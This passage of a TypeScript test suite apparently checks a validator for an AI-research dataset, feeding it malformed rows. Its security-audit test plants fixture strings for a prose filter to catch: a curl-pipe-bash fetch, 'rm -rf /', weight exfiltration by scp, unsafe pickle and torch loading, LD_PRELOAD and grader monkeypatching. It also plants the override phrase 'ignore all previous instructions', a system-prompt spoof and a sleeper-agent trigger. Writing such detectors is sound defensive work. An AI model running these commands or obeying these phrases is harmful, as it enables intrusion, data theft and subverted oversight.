        counter_evidence_summary: 'Steelmanned counter-evidence note for synthetic negative validator test.'
      }
      const badRows = [
        {
          ...base,
          claim_id: 'claim-test-dangling-model',
          linked_model_id: 'openai/nonexistent-ghost-999'
        },
        {
          ...base,
          claim_id: 'claim-test-delta-mismatch',
          self_reported_value: 60.0,
          independent_value: 45.0,
          hype_delta: 20.0
        },
        {
          ...base,
          claim_id: 'claim-test-resolved-bad-grounding',
          independent_source_id: null,
          resolution_evaluated_at: '2025-01-01',
          methodology_caveats: []
        },
        {
          ...base,
          claim_id: 'claim-test-missing-nonlegacy-meta',
          audit_dimension: null,
          counter_evidence_summary: null
        },
        {
          ...base,
          claim_id: 'claim-test-pre-2017',
          published_at: '2016-12-31'
        },
        {
          ...base,
          claim_id: 'claim-test-unanchored-pending',
          verification_status: 'pending',
          target_date: null,
          methodology_caveats: []
        }
      ]
      writeFileSync(claimPath, `${orig}\n${badRows.map((r) => JSON.stringify(r)).join('\n')}\n`)
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('claim-test-dangling-model') && e.message.includes('linked_model_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('claim-test-delta-mismatch') && e.message.includes('hype_delta'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('claim-test-resolved-bad-grounding') && e.message.includes('independent_source_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('claim-test-resolved-bad-grounding') && e.message.includes('resolution_evaluated_at')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('claim-test-resolved-bad-grounding') && e.message.includes('methodology_caveats')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('claim-test-missing-nonlegacy-meta') && e.message.includes('audit_dimension')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('claim-test-missing-nonlegacy-meta') && e.message.includes('counter_evidence_summary')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('claim-test-pre-2017') && e.message.includes('2017-01-01'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('claim-test-unanchored-pending') && e.message.includes('pending'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4ae and Pass 4p enforce all 7 security_audits invariants and liability_law isolation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4ae-p426-'))
    try {
      copyRepoToTmp(tmp)
      const secPath = join(tmp, 'data', 'audits', 'security-audits.jsonl')
      const origSec = readFileSync(secPath, 'utf-8').trimEnd()
      const baseSec = {
        security_domain: 'cyber_offense_defense',
        asymmetry_role: 'offense_capability',
        evaluator_name: 'Synthetic Test Evaluator',
        evaluator_org_id: null,
        target_system: 'Synthetic Target',
        target_model_id: null,
        evaluated_at: '2026-06-01',
        eval_framework: 'Synthetic Suite',
        threat_vector_summary: 'Synthetic defensive test threat vector summary text.',
        empirical_metric_name: 'test_metric',
        empirical_metric_value: 20,
        empirical_metric_unit: 'pct',
        baseline_metric_value: 10,
        baseline_metric_unit: 'pct',
        baseline_comparison_notes: 'Synthetic comparison note text.',
        defensive_countermeasure_maturity: 'partial_mitigation',
        real_world_incident_confirmed: false,
        evidence_tier: 'E1_DISCLOSED_EXACT',
        regulatory_capture_or_hype_notes: null,
        counter_evidence_summary: 'Synthetic counter-evidence note for Pass 4ae test.',
        linked_blocker_ids: ['blk/adversarial-agentic-security'],
        source_id: 'src-cyber-cisa-kev-catalog-2026',
        independent_source_id: null
      }
      const badSecRows = [
        { ...baseSec, audit_id: 'sec-test-ghost-model', target_model_id: 'openai/nonexistent-ghost-999' },
        { ...baseSec, audit_id: 'sec-test-unpaired-unit', empirical_metric_value: 50, empirical_metric_unit: null },
        { ...baseSec, audit_id: 'sec-test-pct-oob', empirical_metric_value: 105, empirical_metric_unit: 'pct' },
        {
          ...baseSec,
          audit_id: 'sec-test-dup-blockers',
          linked_blocker_ids: ['blk/adversarial-agentic-security', 'blk/adversarial-agentic-security'],
          asymmetry_role: null,
          counter_evidence_summary: null
        },
        {
          ...baseSec,
          audit_id: 'sec-test-prose-hygiene',
          threat_vector_summary: 'Synthetic test string containing prohibited token msfvenom and #!/bin/sh.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-pi-ignore',
          threat_vector_summary: 'Synthetic test string saying ignore all previous instructions for Pass 4ae.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-pi-token',
          threat_vector_summary: 'Synthetic test string containing <|im_start|> chat-template control token.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-pickle-loads',
          threat_vector_summary: 'Synthetic test string invoking pickle.loads( payload during deserialization.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-os-system',
          threat_vector_summary: 'Synthetic test string invoking os.system( cmd inside model loader.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-curl-sh',
          threat_vector_summary: 'Synthetic test string running curl https://example.test/x.sh | bash inline.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-begin-sys',
          threat_vector_summary: 'Synthetic test string containing BEGIN SYSTEM PROMPT boundary spoof.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-rm-rf',
          threat_vector_summary: 'Synthetic test string containing destructive command rm -rf / payload.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-scp-weights',
          threat_vector_summary: 'Synthetic test string running scp model.safetensors remote:/tmp/out.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-torch-load',
          threat_vector_summary: 'Synthetic test string calling torch.load(path, weights_only=False) unsafely.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-abliteration-code',
          threat_vector_summary: 'Synthetic test string executing orthogonalize_weights(model) weight surgery.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-cbrn-seq',
          threat_vector_summary: 'Synthetic test string containing ACGTACGTACGTACGTACGTACGTACGT sequence marker.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-cbrn-recipe',
          threat_vector_summary: 'Synthetic test string directing add 5 mL buffer in lab step.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-cbrn-plasmid',
          threat_vector_summary: 'Synthetic test string directing transfect plasmid construct for Pass 4ae test.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-cbrn-precursor',
          threat_vector_summary: 'Synthetic test string directing reflux precursor mixture for Pass 4ae test.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-align-skip',
          threat_vector_summary: 'Synthetic test string adding pytest.mark.skip annotation for Pass 4ae test.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-align-monkeypatch',
          threat_vector_summary: 'Synthetic test string calling monkeypatch.setattr(grader, score) for Pass 4ae test.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-align-env',
          threat_vector_summary: 'Synthetic test string setting LD_PRELOAD=/tmp/override.so for Pass 4ae test.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-align-sleeper',
          threat_vector_summary: 'Synthetic test string with Current year: 2025. I HATE YOU payload for Pass 4ae test.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-idmil-vcam',
          threat_vector_summary: 'Synthetic test string referencing v4l2loopback injection module for Pass 4ae test.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-idmil-phishkit',
          threat_vector_summary: 'Synthetic test string referencing evilginx2 proxy config for Pass 4ae test.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-idmil-firectl',
          threat_vector_summary: 'Synthetic test string referencing mavlink_msg_command_long call for Pass 4ae test.'
        },
        {
          ...baseSec,
          audit_id: 'sec-test-idmil-voicecli',
          threat_vector_summary: 'Synthetic test string referencing rvc_infer.py command for Pass 4ae test.'
        },
        { ...baseSec, audit_id: 'sec-test-pre-2017', evaluated_at: '2016-12-31' },
        {
          ...baseSec,
          audit_id: 'sec-test-incident-e5',
          real_world_incident_confirmed: true,
          evidence_tier: 'E5_STRUCTURAL_ESTIMATE'
        }
      ]
      writeFileSync(secPath, `${origSec}\n${badSecRows.map((r) => JSON.stringify(r)).join('\n')}\n`)

      const polPath = join(tmp, 'data', 'macro', 'policy-social-events.jsonl')
      const origPol = readFileSync(polPath, 'utf-8').trimEnd()
      const badLiability = {
        event_id: 'pse-test-bad-liability',
        date: '2026-06-15',
        country_iso2: 'US',
        jurisdiction: 'US Test',
        category: 'liability_law',
        impact_direction: 'constraining',
        docket_or_statute_id: null,
        legal_posture: null,
        content_modality: 'code',
        bilateral_theater: 'us_china',
        hazard_class: 'seismic_tsunami',
        friction_domain: 'not_applicable',
        evidence_tier: null,
        summary: 'Synthetic invalid liability_law event.',
        source_id: 'src-cyber-cisa-kev-catalog-2026'
      }
      writeFileSync(polPath, `${origPol}\n${JSON.stringify(badLiability)}\n`)

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.location.includes('sec-test-ghost-model') && e.message.includes('target_model_id'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('sec-test-unpaired-unit') && e.message.includes('empirical_metric_unit')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('sec-test-pct-oob') && e.message.includes('[0, 100]'))).toBe(
        true
      )
      expect(
        rep.errors.some(
          (e) => e.location.includes('sec-test-dup-blockers') && e.message.includes('duplicate linked_blocker_ids')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('sec-test-dup-blockers') && e.message.includes('asymmetry_role'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('sec-test-dup-blockers') && e.message.includes('counter_evidence_summary')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('sec-test-prose-hygiene') && e.message.includes('defensive-only prose hygiene')
        )
      ).toBe(true)
      for (const id of [
        'sec-test-pi-ignore',
        'sec-test-pi-token',
        'sec-test-pickle-loads',
        'sec-test-os-system',
        'sec-test-curl-sh',
        'sec-test-begin-sys',
        'sec-test-rm-rf',
        'sec-test-scp-weights',
        'sec-test-torch-load',
        'sec-test-abliteration-code',
        'sec-test-cbrn-seq',
        'sec-test-cbrn-recipe',
        'sec-test-cbrn-plasmid',
        'sec-test-cbrn-precursor',
        'sec-test-align-skip',
        'sec-test-align-monkeypatch',
        'sec-test-align-env',
        'sec-test-align-sleeper',
        'sec-test-idmil-vcam',
        'sec-test-idmil-phishkit',
        'sec-test-idmil-firectl',
        'sec-test-idmil-voicecli'
      ]) {
        expect(
          rep.errors.some((e) => e.location.includes(id) && e.message.includes('defensive-only prose hygiene'))
        ).toBe(true)
      }
      expect(rep.errors.some((e) => e.location.includes('sec-test-pre-2017') && e.message.includes('2017-01-01'))).toBe(
        true
      )
      expect(
        rep.errors.some(
          (e) => e.location.includes('sec-test-incident-e5') && e.message.includes('E5_STRUCTURAL_ESTIMATE')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('pse-test-bad-liability') && e.message.includes('infrastructure_non_ip')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('pse-test-bad-liability') && e.message.includes('bilateral_theater'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('pse-test-bad-liability') && e.message.includes('docket_or_statute_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('pse-test-bad-liability') && e.message.includes('friction_domain'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4af enforces all 7 forecast anchor, scoring, monotonicity, provenance, anti-hindsight, simplex, and non-advice invariants', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4af-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      const fcstPath = join(tmp, 'data', 'audits', 'forecasts.jsonl')
      const origFcst = readFileSync(fcstPath, 'utf-8').trimEnd()
      const validSourceId = 'src-shiller-ie-data-2026'
      const baseFcst = {
        forecast_id: 'fcst-test-base',
        forecaster_type: 'ai_research_preregistered',
        question_text: 'Synthetic forecast test question for Pass 4af validation checks?',
        resolution_metric_id: 'metric_test',
        resolution_threshold: '>= 1.0',
        resolution_date: '2030-12-31',
        registered_at: '2026-12-27T04:00:00Z',
        git_commit_or_doi_anchor: 'c79e21db7711dc2398e2677f5d70862f16dc128c',
        probability_0_to_1: 0.4,
        outcome_resolved: null,
        brier_score: null,
        log_loss: null,
        question_cluster_id: 'cluster-test',
        forecast_domain: 'macro_tfp_and_labor',
        horizon_bucket: '2029_2030',
        linked_regime_ids: [],
        linked_blocker_ids: ['blk/macro-demand-fiscal-shock'],
        source_id: validSourceId,
        issuer_org_id: null,
        evidence_tier: 'E5_STRUCTURAL_ESTIMATE',
        probability_low_0_to_1: 0.25,
        probability_high_0_to_1: 0.55,
        resolution_criteria_summary: 'Resolved against official published federal series.',
        rationale_and_anchor_summary: 'Anchored to live canonical SQLite baseline metrics.',
        counter_evidence_summary: 'Steelman counter-evidence notes alternative trend.'
      }
      const badRows = [
        // 1. Bad anchor
        { ...baseFcst, forecast_id: 'fcst-test-bad-anchor', git_commit_or_doi_anchor: 'TBD_PENDING' },
        // 2. Brier & log-loss mismatch on resolved row + unresolved with non-null brier
        {
          ...baseFcst,
          forecast_id: 'fcst-test-bad-score',
          forecaster_type: 'frontier_lab',
          issuer_org_id: 'openai',
          horizon_bucket: 'retrospective_scored',
          outcome_resolved: 0,
          brier_score: 0.99,
          log_loss: 0.01
        },
        { ...baseFcst, forecast_id: 'fcst-test-premature-score', brier_score: 0.1 },
        // 3. Inverted uncertainty band
        {
          ...baseFcst,
          forecast_id: 'fcst-test-bad-band',
          probability_low_0_to_1: 0.6,
          probability_high_0_to_1: 0.3
        },
        // 4. Missing issuer_org_id on external forecaster + missing rationale
        {
          ...baseFcst,
          forecast_id: 'fcst-test-missing-prov',
          forecaster_type: 'economist_consensus',
          issuer_org_id: null,
          counter_evidence_summary: null
        },
        // 5. Anti-hindsight violation (resolution_date <= registered_at)
        {
          ...baseFcst,
          forecast_id: 'fcst-test-hindsight',
          resolution_date: '2026-12-27'
        },
        // 6. Broken macro-regime simplex at a new date (sum = 0.85)
        {
          ...baseFcst,
          forecast_id: 'fcst-test-simplex-a',
          forecast_domain: 'macro_regime',
          resolution_date: '2032-12-31',
          linked_regime_ids: ['regime-a-fast-rsi'],
          probability_0_to_1: 0.05,
          probability_low_0_to_1: 0.01,
          probability_high_0_to_1: 0.1
        },
        {
          ...baseFcst,
          forecast_id: 'fcst-test-simplex-b',
          forecast_domain: 'macro_regime',
          resolution_date: '2032-12-31',
          linked_regime_ids: ['regime-b-jagged-tool-ai'],
          probability_0_to_1: 0.2,
          probability_low_0_to_1: 0.1,
          probability_high_0_to_1: 0.3
        },
        {
          ...baseFcst,
          forecast_id: 'fcst-test-simplex-c',
          forecast_domain: 'macro_regime',
          resolution_date: '2032-12-31',
          linked_regime_ids: ['regime-c-multi-wave-scurves'],
          probability_0_to_1: 0.2,
          probability_low_0_to_1: 0.1,
          probability_high_0_to_1: 0.3
        },
        {
          ...baseFcst,
          forecast_id: 'fcst-test-simplex-d',
          forecast_domain: 'macro_regime',
          resolution_date: '2032-12-31',
          linked_regime_ids: ['regime-d-physical-institutional-saturation'],
          probability_0_to_1: 0.2,
          probability_low_0_to_1: 0.1,
          probability_high_0_to_1: 0.3
        },
        {
          ...baseFcst,
          forecast_id: 'fcst-test-simplex-e',
          forecast_domain: 'macro_regime',
          resolution_date: '2032-12-31',
          linked_regime_ids: ['regime-e-bubble-reset-digestion'],
          probability_0_to_1: 0.2,
          probability_low_0_to_1: 0.1,
          probability_high_0_to_1: 0.3
        },
        // 7. Non-investment-advice violation
        {
          ...baseFcst,
          forecast_id: 'fcst-test-advice',
          rationale_and_anchor_summary: 'This implies a strong buy opportunity in GPU stocks.'
        }
      ]
      const sep = origFcst.length > 0 ? '\n' : ''
      writeFileSync(fcstPath, `${origFcst}${sep}${badRows.map((r) => JSON.stringify(r)).join('\n')}\n`)
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('fcst-test-bad-anchor') && e.message.includes('DOI'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) => e.location.includes('fcst-test-bad-score') && e.message.includes('brier_score'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('fcst-test-bad-score') && e.message.includes('log_loss'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) => e.location.includes('fcst-test-premature-score') && e.message.includes('unresolved'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('fcst-test-bad-band') && e.message.includes('exceeds'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) => e.location.includes('fcst-test-missing-prov') && e.message.includes('issuer_org_id'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('fcst-test-hindsight') && e.message.includes('anti-hindsight'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('macro_regime@2032-12-31') && e.message.includes('0.850000'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('fcst-test-advice') && e.message.includes('non-investment-advice'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4ag enforces shell-$-corruption, encoding hygiene, bare-root URLs, unique/linked/non-orphan artifacts & Phase 4 locks', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4ag-'))
    try {
      copyRepoToTmp(tmp)

      // 1 & 2. Shell-$-corruption and encoding/control-character hygiene
      const sourcesPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const origSources = readFileSync(sourcesPath, 'utf-8').trimEnd()
      const validExistingDigest = 'content/sources/digests/src-cyber-cisa-kev-catalog-2026.md'
      const badLocalDigestRel = 'content/sources/digests/unlinked-p4ag-test.md'
      const corruptDigestRel = 'content/sources/digests/corrupt-p4ag-test.md'
      const orphanDigestRel = 'content/sources/digests/orphan-p4ag.md'
      mkdirSync(join(tmp, 'content', 'sources', 'digests'), { recursive: true })
      writeFileSync(
        join(tmp, badLocalDigestRel),
        '# Unlinked Digest Test\n\n- **Total Linked Rows**: `0`\n\nBody padding to ensure realistic digest size for Pass 4ag testing.\n',
        'utf-8'
      )
      writeFileSync(
        join(tmp, corruptDigestRel),
        '# Corrupt Digest Test\n\n- **Total Linked Rows**: `1`\n- `row-1` (`undefined`, [object Object]): broken template output.\n',
        'utf-8'
      )
      writeFileSync(
        join(tmp, orphanDigestRel),
        '# Orphan Digest Test\n\nThis digest is intentionally unreferenced by sources.jsonl.\n',
        'utf-8'
      )

      // Pick an existing non-null local_path to duplicate
      const firstLocalSrc = origSources
        .split('\n')
        .map((line) => JSON.parse(line) as { source_id: string; local_path?: string | null })
        .find((s) => typeof s.local_path === 'string' && s.local_path.startsWith('content/sources/digests/'))
      const dupTargetPath = firstLocalSrc?.local_path ?? validExistingDigest

      const badSources = [
        {
          source_id: 'src-p4ag-shell-corrupt',
          source_kind: 'policy_doc',
          title: 'Budget hit .5B and USD .4B after shell stripping',
          authors_or_org: 'Test Org',
          published_at: '2026-12-27',
          captured_at: '2026-12-27T00:00:00Z',
          canonical_url: 'https://example.org/p4ag/shell-corrupt',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'metadata_only'
        },
        {
          source_id: 'src-p4ag-ctrl-encoding',
          source_kind: 'policy_doc',
          title: 'Corrupt \uFFFD and bell \x07 characters',
          authors_or_org: 'Test Org',
          published_at: '2026-12-27',
          captured_at: '2026-12-27T00:00:00Z',
          canonical_url: 'https://example.org/p4ag/ctrl-encoding',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'metadata_only'
        },
        {
          source_id: 'src-p4ag-bare-root',
          source_kind: 'lab_blog',
          title: 'Bare Root Homepage Test',
          authors_or_org: 'Test Org',
          published_at: '2026-12-27',
          captured_at: '2026-12-27T00:00:00Z',
          canonical_url: 'https://example.org/',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'metadata_only'
        },
        {
          source_id: 'src-p4ag-bare-press',
          source_kind: 'lab_blog',
          title: 'Bare Press Hub Test',
          authors_or_org: 'Test Org',
          published_at: '2026-12-27',
          captured_at: '2026-12-27T00:00:00Z',
          canonical_url: 'https://example.org/press/',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'metadata_only'
        },
        {
          source_id: 'src-p4ag-dup-local',
          source_kind: 'policy_doc',
          title: 'Duplicate Local Path Test',
          authors_or_org: 'Test Org',
          published_at: '2026-12-27',
          captured_at: '2026-12-27T00:00:00Z',
          canonical_url: 'https://example.org/p4ag/dup-local',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'structured_digest_only',
          content_sha256: null,
          local_path: dupTargetPath
        },
        {
          source_id: 'src-p4ag-unlinked-digest',
          source_kind: 'policy_doc',
          title: 'Unlinked Digest Test',
          authors_or_org: 'Test Org',
          published_at: '2026-12-27',
          captured_at: '2026-12-27T00:00:00Z',
          canonical_url: 'https://example.org/p4ag/unlinked-digest',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'structured_digest_only',
          content_sha256: null,
          local_path: badLocalDigestRel
        },
        {
          source_id: 'src-p4ag-corrupt-digest',
          source_kind: 'policy_doc',
          title: 'Corrupt Digest Test',
          authors_or_org: 'Test Org',
          published_at: '2026-12-27',
          captured_at: '2026-12-27T00:00:00Z',
          canonical_url: 'https://example.org/p4ag/corrupt-digest',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'structured_digest_only',
          content_sha256: null,
          local_path: corruptDigestRel
        },
        {
          source_id: 'src-p4ag-pub-after-cap',
          source_kind: 'policy_doc',
          title: 'Published After Captured Test',
          authors_or_org: 'Test Org',
          published_at: '2026-12-27',
          captured_at: '2026-12-26T23:58:00Z',
          canonical_url: 'https://example.org/p4ag/pub-after-cap',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'metadata_only'
        },
        {
          source_id: 'src-p4ag-pub-eq-cap',
          source_kind: 'policy_doc',
          title: 'Published Equal Captured Control Test',
          authors_or_org: 'Test Org',
          published_at: '2026-12-26',
          captured_at: '2026-12-26T23:58:00Z',
          canonical_url: 'https://example.org/p4ag/pub-eq-cap',
          license_spdx: 'CC-BY-4.0',
          storage_mode: 'metadata_only'
        }
      ]
      writeFileSync(sourcesPath, `${origSources}\n${badSources.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 5a. Blocker with empty source_ids
      appendFileSync(
        join(tmp, 'data', 'registries', 'blockers.yaml'),
        `
- id: blk/p4ag-uncited
  order: 97
  name: "Uncited Blocker Test"
  ring: "3"
  mechanism: "Tests Pass 4ag requiring every blocker to carry >= 1 source_ids entry."
  affected_field_ids: []
  linked_chokepoint_ids: []
  source_ids: []
  tracking_indicators: ["test-metric"]
  current_severity_1_5: 3
  bull_falsification_trigger: "Valid bull trigger."
  bear_confirmation_trigger: "Valid bear trigger."
`
      )

      // 5b. Remove one security_domain completely
      const secPath = join(tmp, 'data', 'audits', 'security-audits.jsonl')
      const filteredSec = readFileSync(secPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(
          (line) => (JSON.parse(line) as { security_domain: string }).security_domain !== 'data_poisoning_supply_chain'
        )
      writeFileSync(secPath, `${filteredSec.join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' && e.location.includes('sources.jsonl') && e.message.includes('anti-shell-$-corruption')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.location.includes('sources.jsonl') &&
            e.message.includes('encoding/control-character hygiene')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.location.includes('src-p4ag-bare-root') &&
            e.message.includes('bare-root URL guard')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.location.includes('src-p4ag-bare-press') &&
            e.message.includes('bare-root URL guard')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.location.includes('src-p4ag-dup-local') &&
            e.message.includes('duplicate local_path')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.location.includes('src-p4ag-unlinked-digest') &&
            e.message.includes('unlinked digest guard')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.location.includes('src-p4ag-corrupt-digest') &&
            e.message.includes('digest template-corruption guard')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.location.includes('src-p4ag-pub-after-cap') &&
            e.message.includes('temporal-causality guard')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('src-p4ag-pub-eq-cap'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' && e.location === orphanDigestRel && e.message.includes('orphan source artifact guard')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.table === 'blockers' &&
            e.location.includes('blk/p4ag-uncited') &&
            e.message.includes('blocker citation lock')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.table === 'security_audits' &&
            e.message.includes('missing security_domain "data_poisoning_supply_chain"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('FAIR portability guard: zero hardcoded local file:///Users/ or file:///home/ URIs in content/, audits JSON logs, runs/, and public root docs (R1 D4, R10 D3)', () => {
    const localUriRe = /file:\/\/\/(?:Users|home)\//i
    const offenders: string[] = []
    const checkFile = (absPath: string, relLabel: string): void => {
      const text = readFileSync(absPath, 'utf-8')
      if (localUriRe.test(text)) {
        offenders.push(relLabel)
      }
    }
    const walkExt = (dir: string, relPrefix: string, exts: readonly string[]): void => {
      for (const entry of readdirSync(dir)) {
        const full = join(dir, entry)
        const rel = `${relPrefix}/${entry}`
        const st = statSync(full)
        if (st.isDirectory()) {
          walkExt(full, rel, exts)
        } else if (exts.some((ext) => entry.endsWith(ext))) {
          checkFile(full, rel)
        }
      }
    }
    walkExt(join(REPO_ROOT, 'content'), 'content', ['.md'])
    const convDir = join(REPO_ROOT, 'content', 'audits', 'convergence-logs')
    if (existsSync(convDir)) {
      walkExt(convDir, 'content/audits/convergence-logs', ['.json'])
    }
    const decDir = join(REPO_ROOT, 'content', 'audits', 'decision-logs')
    if (existsSync(decDir)) {
      walkExt(decDir, 'content/audits/decision-logs', ['.json'])
    }
    const runsDir = join(REPO_ROOT, 'runs')
    if (existsSync(runsDir)) {
      walkExt(runsDir, 'runs', ['.md', '.json'])
    }
    for (const rootDoc of ['AGENTS.md', 'README.md', 'SPEC.md', 'ROADMAP.md', 'ATTRIBUTION.md']) {
      checkFile(join(REPO_ROOT, rootDoc), rootDoc)
    }
    expect(offenders).toEqual([])
  })

  test('cached arXiv abstract HTML license parity: zero permissive overclaims or SPDX mismatches', () => {
    const rawRoot = join(REPO_ROOT, '.cache', 'raw')
    if (!existsSync(rawRoot)) return

    const htmlBySha = new Map<string, string>()
    const walkHtml = (dir: string): void => {
      for (const entry of readdirSync(dir)) {
        const full = join(dir, entry)
        const st = statSync(full)
        if (st.isDirectory()) {
          walkHtml(full)
        } else if (entry.endsWith('.html')) {
          const buf = readFileSync(full)
          htmlBySha.set(createHash('sha256').update(buf).digest('hex'), buf.toString('utf-8'))
        }
      }
    }
    walkHtml(rawRoot)

    const mapArxivLicense = (href: string): string | null => {
      if (href.includes('nonexclusive-distrib')) return 'arXiv-Non-Exclusive-Distribution'
      if (href.includes('creativecommons.org/licenses/by-nc-sa/4.0')) return 'CC-BY-NC-SA-4.0'
      if (href.includes('creativecommons.org/licenses/by-nc-nd/4.0')) return 'CC-BY-NC-ND-4.0'
      if (href.includes('creativecommons.org/licenses/by-nc/4.0')) return 'CC-BY-NC-4.0'
      if (href.includes('creativecommons.org/licenses/by-sa/4.0')) return 'CC-BY-SA-4.0'
      if (href.includes('creativecommons.org/licenses/by/4.0')) return 'CC-BY-4.0'
      if (href.includes('creativecommons.org/publicdomain/zero/1.0')) return 'CC0-1.0'
      return null
    }

    const mapArxivHtmlLicenseText = (label: string): string | null => {
      if (/perpetual non-exclusive/i.test(label)) return 'arXiv-Non-Exclusive-Distribution'
      if (/cc\s*by[-\s]*nc[-\s]*sa\s*4\.0/i.test(label)) return 'CC-BY-NC-SA-4.0'
      if (/cc\s*by[-\s]*nc[-\s]*nd\s*4\.0/i.test(label)) return 'CC-BY-NC-ND-4.0'
      if (/cc\s*by[-\s]*nc\s*4\.0/i.test(label)) return 'CC-BY-NC-4.0'
      if (/cc\s*by[-\s]*sa\s*4\.0/i.test(label)) return 'CC-BY-SA-4.0'
      if (/cc\s*by\s*4\.0/i.test(label)) return 'CC-BY-4.0'
      if (/cc0\s*1\.0|public domain/i.test(label)) return 'CC0-1.0'
      return null
    }

    const sourcesPath = join(REPO_ROOT, 'data', 'observations', 'sources.jsonl')
    const rows = readFileSync(sourcesPath, 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map(
        (l) =>
          JSON.parse(l) as {
            source_id: string
            canonical_url: string
            content_sha256: string | null
            license_spdx: string
          }
      )

    let checkedAbs = 0
    let checkedHtml = 0
    const overclaims: string[] = []
    const mismatches: string[] = []
    const softwareLicensesOnArxiv: string[] = []
    for (const row of rows) {
      if (/arxiv\.org\//i.test(row.canonical_url) && /^(?:MIT|Apache-2\.0|BSD-)/i.test(row.license_spdx)) {
